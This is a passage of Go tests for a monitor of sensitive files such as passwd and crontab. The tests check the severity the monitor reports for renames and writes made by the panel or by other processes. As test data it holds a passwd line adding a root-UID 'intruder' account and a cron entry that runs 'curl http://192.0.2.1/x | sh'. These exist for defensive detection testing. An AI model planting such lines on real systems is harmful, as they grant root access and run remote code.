			written := SensitiveFileEvent{PID: otherPID, Comm: "tool", Dev: original.Dev, Ino: original.Ino, Mask: 2}
			renamed := h.replace("passwd", "changed\n", 0, panelPID)
			h.receive(written, renamed)
			h.flush()
			h.refresh("passwd")
			h.expect("after the refresh", "passwd HIGH other", "passwd WARNING panel")
		})
	}
}

// The hook also runs for a rename that then fails. The file is still watched.
func TestSensitiveFileWriteAfterAFailedRename(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	original, temp := h.id(h.path("passwd")), h.id(h.write("passwd.new", "never lands\n"))
	h.receive(SensitiveFileEvent{PID: panelPID, Root: true, Comm: "tool", Dev: temp.Dev, Ino: temp.Ino, Replaced: original.Ino})
	h.write("passwd", "intruder:x:0:0\n")
	h.receive(SensitiveFileEvent{PID: otherPID, Comm: "tool", Dev: original.Dev, Ino: original.Ino, Mask: 2})
	h.expect("after the write", "passwd HIGH other")
}

// Both changes are reported, whichever of the two is the panel's.
func TestSensitiveFileWriteAfterARenameHasItsOwnWriter(t *testing.T) {
	for name, tc := range map[string]struct {
		file, renamer, writer string
	}{
		"intruder writes":             {"passwd", "panel", "other"},
		"intruder renames":            {"passwd", "other", "panel"},
		"intruder writes, crontab":    {"crontab", "panel", "other"},
		"intruder renames, a crontab": {"crontab", "other", "panel"},
	} {
		t.Run(name, func(t *testing.T) {
			h := newRenameFixture(t, tc.file)
			pid := map[string]uint32{"panel": panelPID, "other": otherPID}
			severity := map[string]string{"panel": "WARNING", "other": "HIGH"}
			renamed := h.replace(tc.file, "changed\n", 0, pid[tc.renamer])
			h.receive(renamed)
			h.write(tc.file, "changed\nmore\n")
			h.receive(SensitiveFileEvent{PID: pid[tc.writer], Comm: "tool", Dev: renamed.Dev, Ino: renamed.Ino, Mask: 2})
			h.flush()
			h.expect("after the write", tc.file+" "+severity[tc.writer]+" "+tc.writer)
			h.refresh(tc.file)
			h.expect("after the refresh", tc.file+" "+severity[tc.renamer]+" "+tc.renamer)
		})
	}
}

// A finding the full queue refused goes out later with the same writer.
func TestSensitiveFileRenameIsRetriedWithItsWriter(t *testing.T) {
	h := newRenameFixture(t, "passwd")
	h.receive(h.replace("passwd", "changed\n", 0, panelPID))
	h.panel = false
	h.flush()
	free := h.s.alertCh
	h.s.alertCh = make(chan alert.Finding)
	h.refresh("passwd")
	h.s.alertCh = free
	h.expect("while the queue is full")
	h.refresh("passwd")
	h.expect("after the retry", "passwd WARNING panel")
}

// The refresh has reasons of its own for a lower severity or for silence. A
// rename must not lose them.
func TestSensitiveFileRenameKeepsTheRefreshRules(t *testing.T) {
	h := newRenameFixture(t, "cron.d/job")
	job := "30 4 * * * root /usr/bin/true\n"
	h.write("cron.d/job", job)
	h.s.digests, _ = checks.NextSensitiveDigests(nil, []string{h.path("cron.d/job")})
	h.receive(h.replace("cron.d/job", strings.Replace(job, "30 4", "11 5", 1), 0, otherPID))
	h.flush()
	h.refresh("cron.d/job")
	h.expect("after a new time of day", "job WARNING other")

	h.receive(h.replace("cron.d/job", "* * * * * root curl http://192.0.2.1/x | sh\n", 0, panelPID))
	h.flush()
	h.refresh("cron.d/job")
	h.expect("after a payload", "job HIGH panel")
}
